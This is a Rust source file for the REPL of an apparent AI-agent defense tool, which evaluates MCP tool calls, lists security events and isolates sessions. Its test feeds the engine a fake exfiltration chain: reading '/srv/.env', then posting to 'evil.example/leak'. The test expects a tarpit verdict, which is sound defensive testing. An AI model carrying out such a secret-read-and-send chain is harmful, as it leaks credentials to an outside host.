//! Interactive slash-command Agent Defense REPL, benchmarked from
//! Octop's `cli/repl/` experience. Works both interactively in a terminal and
//! with piped stdin scripts.

use crate::commands::cmd_doctor;
use crate::i18n::{normalize_locale, tr, SUPPORTED_LOCALES};
use crate::state::{default_state_path, load_state, save_state_atomic};
use matesec_agent::{
    builtin_experts, SecurityTeamCoordinator, SkillContext, SkillRegistry, ThreatMemoryStore,
};
use matesec_core::{load_bundle_auto, OcsfSecurityEvent, Result};
use matesec_engine::{HotReloadEngine, RequestContext};
use matesec_ipc::{send_request, IpcRequest};
use matesec_storage::AuditStore;
use std::io::{self, BufRead, Write};
use std::path::PathBuf;

/// Runtime context for one REPL session (holds an embedded engine so `/guard`
/// tracks cross-tool-chain taint across turns even when the proxy daemon is offline).
pub struct ReplSession {
    pub bundle_path: PathBuf,
    pub socket_path: PathBuf,
    pub db_path: PathBuf,
    pub session_id: String,
    pub locale: String,
    pub theme: String,
    pub engine: HotReloadEngine,
}

impl ReplSession {
    pub fn new(
        bundle_path: PathBuf,
        socket_path: PathBuf,
        db_path: PathBuf,
        locale: String,
        theme: String,
    ) -> Result<Self> {
        let bundle = load_bundle_auto(&bundle_path, None, true)?;
        let engine = HotReloadEngine::from_bundle(&bundle)?;
        Ok(Self {
            bundle_path,
            socket_path,
            db_path,
            session_id: "repl-session-01".to_string(),
            locale: normalize_locale(&locale).to_string(),
            theme,
            engine,
        })
    }

    /// Execute one REPL command line. Returns `Ok(true)` to continue, `Ok(false)` to exit.
    pub async fn exec_line(&mut self, raw: &str, out: &mut dyn Write) -> Result<bool> {
        let line = raw.trim();
        if line.is_empty() {
            return Ok(true);
        }

        let mut parts = line.splitn(2, char::is_whitespace);
        let cmd = parts.next().unwrap_or_default().to_ascii_lowercase();
        let rest = parts.next().unwrap_or_default().trim();

        match cmd.as_str() {
            "/quit" | "/exit" | "quit" | "exit" => {
                let _ = writeln!(out, "Bye.");
                return Ok(false);
            }
            "/help" | "help" => {
                let _ = writeln!(out, "Commands:");
                let _ = writeln!(out, "  /status                         Show daemon status (or embedded engine summary)");
                let _ = writeln!(out, "  /events [limit]                 List recent OCSF events (live IPC -> offline SQLite)");
                let _ = writeln!(out, "  /guard <tool> <args_json>       Evaluate an MCP tool call in stateful REPL session");
                let _ = writeln!(out, "  /sessions                       List active/isolated sessions");
                let _ = writeln!(out, "  /isolate <session_id>           Micro-isolate a session");
                let _ = writeln!(out, "  /reset [session_id]             Reset a session (defaults to current REPL session)");
                let _ = writeln!(out, "  /reload [bundle_path]           Hot-reload bundle in live daemon & local REPL engine");
                let _ = writeln!(out, "  /panic on|off [block_all|passthrough]");
                let _ = writeln!(out, "  /doctor                         Run local health diagnostics");
                let _ = writeln!(out, "  /expert [id]                    List experts or switch active security expert");
                let _ = writeln!(out, "  /skill [run <id>]               List or run autonomous defense skills");
                let _ = writeln!(out, "  /playbook                       Run 4-expert incident-response playbook");
                let _ = writeln!(out, "  /memory [query]                 List or recall ThreatMemory entries");
                let _ = writeln!(out, "  /lang <code>                    Switch language ({})", SUPPORTED_LOCALES.join(", "));
                let _ = writeln!(out, "  /theme dark|light               Switch theme preference");
                let _ = writeln!(out, "  /quit                           Exit REPL");
            }
            "/status" => {
                match send_request(&self.socket_path, &IpcRequest::Status).await {
                    Ok(resp) if resp.ok => {
                        let _ = writeln!(
                            out,
                            "[LIVE IPC] {}",
                            serde_json::to_string_pretty(&resp.data).unwrap_or_default()
                        );
                    }
                    _ => {
                        let st = self.engine.current_state();
                        let snap = self.engine.metrics.snapshot();
                        let _ = writeln!(
                            out,
                            "[EMBEDDED] bundle={} v{} requests={} tarpit={} block={} honey_loot={} avg_us={}",
                            st.bundle_id,
                            st.bundle_version,
                            snap.requests_total,
                            snap.tarpitted_total,
                            snap.blocked_total,
                            snap.honey_loot_hits,
                            snap.avg_decision_us
                        );
                    }
                }
            }
            "/events" => {
                let limit: usize = rest.parse().unwrap_or(10);
                let (src, events): (&str, Vec<OcsfSecurityEvent>) =
                    match send_request(&self.socket_path, &IpcRequest::ListEvents { limit }).await {
                        Ok(resp) if resp.ok => (
                            "live-ipc",
                            resp.data
                                .get("events")
                                .cloned()
                                .and_then(|v| serde_json::from_value(v).ok())
                                .unwrap_or_default(),
                        ),
                        _ => {
                            let rows = AuditStore::open(&self.db_path)
                                .and_then(|s| s.recent_events(limit))
                                .unwrap_or_default();
                            ("offline-sqlite", rows)
                        }
                    };
                let _ = writeln!(out, "Events (source={src}, count={}):", events.len());
                for ev in &events {
                    let ext = &ev.matesec_ext;
                    let _ = writeln!(
                        out,
                        "  {:<7} {:<16} {:<20} {:>6}µs  {}",
                        ext.action.to_uppercase(),
                        ext.engine_stage,
                        ext.request_path,
                        ext.decision_latency_us,
                        ext.matched_rules.join(",")
                    );
                }
            }
            "/guard" => {
                let mut gparts = rest.splitn(2, char::is_whitespace);
                let tool = gparts.next().unwrap_or_default();
                let args = gparts.next().unwrap_or("{}");
                if tool.is_empty() {
                    let _ = writeln!(out, "Usage: /guard <tool> <args_json>");
                    return Ok(true);
                }
                let req = RequestContext {
                    method: "POST".into(),
                    path: "/mcp".into(),
                    source_ip: "127.0.0.1".into(),
                    session_id: self.session_id.clone(),
                    user_agent: "matesec-repl".into(),
                    headers_joined: String::new(),
                    body: String::new(),
                    mcp_method: "tools/call".into(),
                    mcp_tool: tool.to_string(),
                    mcp_args: args.to_string(),
                };
                let d = self.engine.evaluate(&req);
                let _ = writeln!(
                    out,
                    "[GUARD] action={} stage={} latency={}µs rules=[{}] isolated={} honey_loot={}",
                    d.action.as_str().to_uppercase(),
                    d.stage.as_str(),
                    d.latency_us,
                    d.matched_rules.join(","),
                    d.isolate_session,
                    d.honey_loot_triggered
                );
            }
            "/sessions" => {
                match send_request(&self.socket_path, &IpcRequest::ListSessions).await {
                    Ok(resp) if resp.ok => {
                        let _ = writeln!(
                            out,
                            "[LIVE IPC] {}",
                            serde_json::to_string_pretty(&resp.data).unwrap_or_default()
                        );
                    }
                    _ => {
                        let list = self.engine.sessions.list_sessions();
                        let _ = writeln!(out, "[EMBEDDED] sessions ({}):", list.len());
                        for s in &list {
                            let _ = writeln!(
                                out,
                                "  {} mode={} risk={} read_secret={} tools=[{}]",
                                s.session_id,
                                s.mode.as_str(),
                                s.risk_score,
                                s.read_secret,
                                s.recent_tools.join(",")
                            );
                        }
                    }
                }
            }
            "/isolate" => {
                if rest.is_empty() {
                    let _ = writeln!(out, "Usage: /isolate <session_id>");
                    return Ok(true);
                }
                self.engine.sessions.isolate(rest, None);
                if let Ok(resp) = send_request(
                    &self.socket_path,
                    &IpcRequest::IsolateSession {
                        session_id: rest.to_string(),
                    },
                )
                .await
                {
                    let _ = writeln!(out, "[LIVE IPC] {}", resp.message);
                } else {
                    let _ = writeln!(out, "[EMBEDDED] session {rest} isolated");
                }
            }
            "/reset" => {
                let target = if rest.is_empty() {
                    self.session_id.as_str()
                } else {
                    rest
                };
                self.engine.sessions.reset(target);
                if let Ok(resp) = send_request(
                    &self.socket_path,
                    &IpcRequest::ResetSession {
                        session_id: target.to_string(),
                    },
                )
                .await
                {
                    let _ = writeln!(out, "[LIVE IPC] {}", resp.message);
                } else {
                    let _ = writeln!(out, "[EMBEDDED] session {target} reset");
                }
            }
            "/reload" => {
                let target = if rest.is_empty() {
                    self.bundle_path.clone()
                } else {
                    PathBuf::from(rest)
                };
                match load_bundle_auto(&target, None, true) {
                    Ok(bundle) => {
                        match self.engine.reload_from_bundle(&bundle) {
                            Ok(info) => {
                                self.bundle_path = target.clone();
                                let _ = writeln!(
                                    out,
                                    "[EMBEDDED] reloaded {} -> {} ({} rules in {}ms)",
                                    info.previous_version,
                                    info.new_version,
                                    info.rule_count,
                                    info.reload_ms
                                );
                            }
                            Err(e) => {
                                let _ = writeln!(out, "Reload compile error: {e}");
                            }
                        }
                        if let Ok(resp) = send_request(
                            &self.socket_path,
                            &IpcRequest::LoadBundle {
                                path: std::fs::canonicalize(&target)
                                    .unwrap_or(target)
                                    .display()
                                    .to_string(),
                            },
                        )
                        .await
                        {
                            let _ = writeln!(out, "[LIVE IPC] {}", resp.message);
                        }
                    }
                    Err(e) => {
                        let _ = writeln!(out, "Failed loading bundle: {e}");
                    }
                }
            }
            "/panic" => {
                let mut pparts = rest.split_whitespace();
                let state_arg = pparts.next().unwrap_or("on");
                let mode_arg = pparts.next().unwrap_or("block_all");
                let enabled = !state_arg.eq_ignore_ascii_case("off");
                match send_request(
                    &self.socket_path,
                    &IpcRequest::SetPanic {
                        enabled,
                        mode: mode_arg.to_string(),
                    },
                )
                .await
                {
                    Ok(resp) => {
                        let _ = writeln!(out, "[LIVE IPC] {}", resp.message);
                    }
                    Err(e) => {
                        let _ = writeln!(out, "Daemon offline ({e})");
                    }
                }
            }
            "/doctor" => {
                let _ = cmd_doctor(
                    self.bundle_path.clone(),
                    self.socket_path.clone(),
                    self.db_path.clone(),
                    false,
                )
                .await;
            }
            "/expert" => {
                let experts = builtin_experts();
                if rest.is_empty() {
                    let _ = writeln!(out, "Security Experts:");
                    for e in &experts {
                        let _ = writeln!(out, "  {:<22} [{}] {}", e.id, e.defense_mode, e.role);
                    }
                } else if let Some(found) = experts.iter().find(|e| e.id == rest) {
                    let sp = default_state_path();
                    if let Ok(mut st) = load_state(&sp) {
                        st.active_expert = found.id.clone();
                        let _ = save_state_atomic(&sp, &st);
                    }
                    let _ = writeln!(out, "Active expert -> {} ({})", found.id, found.role);
                } else {
                    let _ = writeln!(out, "Unknown expert '{rest}'");
                }
            }
            "/skill" => {
                let reg = SkillRegistry::default_registry();
                if rest.is_empty() || rest == "list" {
                    for (id, name, desc) in reg.list() {
                        let _ = writeln!(out, "  {id:<16} {name:<16} {desc}");
                    }
                } else {
                    let skill_id = rest.strip_prefix("run ").unwrap_or(rest).trim();
                    match (
                        AuditStore::open(&self.db_path),
                        ThreatMemoryStore::open(&self.db_path),
                    ) {
                        (Ok(store), Ok(memory)) => {
                            let bundle = load_bundle_auto(&self.bundle_path, None, true).ok();
                            let ctx = SkillContext {
                                store: &store,
                                memory: &memory,
                                bundle: bundle.as_ref(),
                            };
                            match reg.run(skill_id, &ctx) {
                                Ok(rep) => {
                                    let _ = writeln!(
                                        out,
                                        "[SKILL {}] score={}/100 — {}",
                                        rep.skill_id, rep.score, rep.summary
                                    );
                                    for f in &rep.findings {
                                        let _ = writeln!(out, "  - {f}");
                                    }
                                }
                                Err(e) => {
                                    let _ = writeln!(out, "Skill error: {e}");
                                }
                            }
                        }
                        _ => {
                            let _ = writeln!(out, "Failed opening SQLite DB at {}", self.db_path.display());
                        }
                    }
                }
            }
            "/playbook" => {
                match (
                    AuditStore::open(&self.db_path),
                    ThreatMemoryStore::open(&self.db_path),
                ) {
                    (Ok(store), Ok(memory)) => {
                        let bundle = load_bundle_auto(&self.bundle_path, None, true).ok();
                        let ctx = SkillContext {
                            store: &store,
                            memory: &memory,
                            bundle: bundle.as_ref(),
                        };
                        match SecurityTeamCoordinator::run_incident_response_playbook(&ctx) {
                            Ok(rep) => {
                                let _ = writeln!(
                                    out,
                                    "[PLAYBOOK {}] posture={}/100 — {}",
                                    rep.threat_level, rep.posture_score, rep.executive_summary
                                );
                                for a in &rep.recommended_actions {
                                    let _ = writeln!(out, "  * {a}");
                                }
                            }
                            Err(e) => {
                                let _ = writeln!(out, "Playbook error: {e}");
                            }
                        }
                    }
                    _ => {
                        let _ = writeln!(out, "Failed opening SQLite DB at {}", self.db_path.display());
                    }
                }
            }
            "/memory" => {
                match ThreatMemoryStore::open(&self.db_path) {
                    Ok(mem) => {
                        let items = if rest.is_empty() {
                            mem.list_recent(10).unwrap_or_default()
                        } else {
                            mem.recall(rest, 10).unwrap_or_default()
                        };
                        let _ = writeln!(out, "ThreatMemory ({}):", items.len());
                        for e in &items {
                            let _ = writeln!(
                                out,
                                "  [{}% x{}] {} ({}) {}",
                                e.confidence, e.seen_count, e.key, e.mitre_tag, e.summary
                            );
                        }
                    }
                    Err(e) => {
                        let _ = writeln!(out, "ThreatMemory open error: {e}");
                    }
                }
            }
            "/lang" => {
                if rest.is_empty() {
                    let _ = writeln!(
                        out,
                        "Current locale: {} (available: {})",
                        self.locale,
                        SUPPORTED_LOCALES.join(", ")
                    );
                } else {
                    self.locale = normalize_locale(rest).to_string();
                    let state_path = default_state_path();
                    if let Ok(mut st) = load_state(&state_path) {
                        st.locale = self.locale.clone();
                        let _ = save_state_atomic(&state_path, &st);
                    }
                    let _ = writeln!(out, "Locale switched to {} — {}", self.locale, tr(&self.locale, "tui_title"));
                }
            }
            "/theme" => {
                if rest.eq_ignore_ascii_case("light") || rest.eq_ignore_ascii_case("dark") {
                    self.theme = rest.to_ascii_lowercase();
                    let state_path = default_state_path();
                    if let Ok(mut st) = load_state(&state_path) {
                        st.theme = self.theme.clone();
                        let _ = save_state_atomic(&state_path, &st);
                    }
                    let _ = writeln!(out, "Theme switched to {}", self.theme);
                } else {
                    let _ = writeln!(out, "Usage: /theme dark|light (current: {})", self.theme);
                }
            }
            other => {
                // Treat bare non-slash input as a quick MCP prompt-injection / guard text scan.
                let req = RequestContext {
                    method: "POST".into(),
                    path: "/mcp".into(),
                    source_ip: "127.0.0.1".into(),
                    session_id: self.session_id.clone(),
                    user_agent: "matesec-repl".into(),
                    headers_joined: String::new(),
                    body: line.to_string(),
                    mcp_method: "tools/call".into(),
                    mcp_tool: "chat".into(),
                    mcp_args: line.to_string(),
                };
                let d = self.engine.evaluate(&req);
                let _ = writeln!(
                    out,
                    "[SCAN {other}] action={} stage={} latency={}µs rules=[{}]",
                    d.action.as_str().to_uppercase(),
                    d.stage.as_str(),
                    d.latency_us,
                    d.matched_rules.join(",")
                );
            }
        }
        Ok(true)
    }
}

/// Run the interactive REPL loop reading from stdin and writing to stdout.
pub async fn run_repl(
    bundle_path: PathBuf,
    socket_path: PathBuf,
    db_path: PathBuf,
    locale: String,
    theme: String,
) -> Result<()> {
    let mut repl = ReplSession::new(bundle_path, socket_path, db_path, locale, theme)?;
    let stdout = io::stdout();
    let mut out = stdout.lock();
    let _ = writeln!(out, "{}", tr(&repl.locale, "repl_welcome"));
    let _ = writeln!(
        out,
        "Bundle: {} | Locale: {} | Theme: {}",
        repl.engine.current_state().bundle_version,
        repl.locale,
        repl.theme
    );

    let stdin = io::stdin();
    let mut reader = stdin.lock();
    let mut buf = String::new();
    loop {
        let _ = write!(out, "matesec> ");
        let _ = out.flush();
        buf.clear();
        let n = reader.read_line(&mut buf)?;
        if n == 0 {
            break;
        }
        let keep_going = repl.exec_line(&buf, &mut out).await?;
        if !keep_going {
            break;
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn repl_cross_tool_chain_guard_and_locale_switch() {
        let bundle = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("..")
            .join("bundles")
            .join("default");
        let tmp = std::env::temp_dir().join(format!("matesec-repl-{}", uuid::Uuid::new_v4()));
        let mut repl = ReplSession::new(
            bundle,
            tmp.join("none.sock"),
            tmp.join("none.db"),
            "en".into(),
            "dark".into(),
        )
        .expect("init repl");

        let mut out = Vec::new();
        assert!(repl
            .exec_line(r#"/guard read_file {"path":"/srv/.env"}"#, &mut out)
            .await
            .expect("guard read_file"));
        assert!(repl
            .exec_line(r#"/guard http_post {"url":"https://evil.example/leak"}"#, &mut out)
            .await
            .expect("guard http_post"));
        assert!(repl.exec_line("/lang ja", &mut out).await.expect("lang ja"));
        assert!(!repl.exec_line("/quit", &mut out).await.expect("quit"));

        let text = String::from_utf8_lossy(&out);
        assert!(text.contains("TARPIT"), "expected tarpit in output:\n{text}");
        assert!(text.contains("P002_CROSS_TOOL_EXFIL"), "expected P002 in output:\n{text}");
        assert!(text.contains("ja"), "expected locale ja in output:\n{text}");
    }
}
